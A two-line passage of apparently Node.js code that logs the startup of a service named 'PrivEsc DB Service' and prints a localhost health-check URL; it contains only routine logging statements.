console.log(`[INFO] PrivEsc DB Service listening on port ${PORT}`);
console.log(`[INFO] Health check: http://localhost:${PORT}/api/health`);
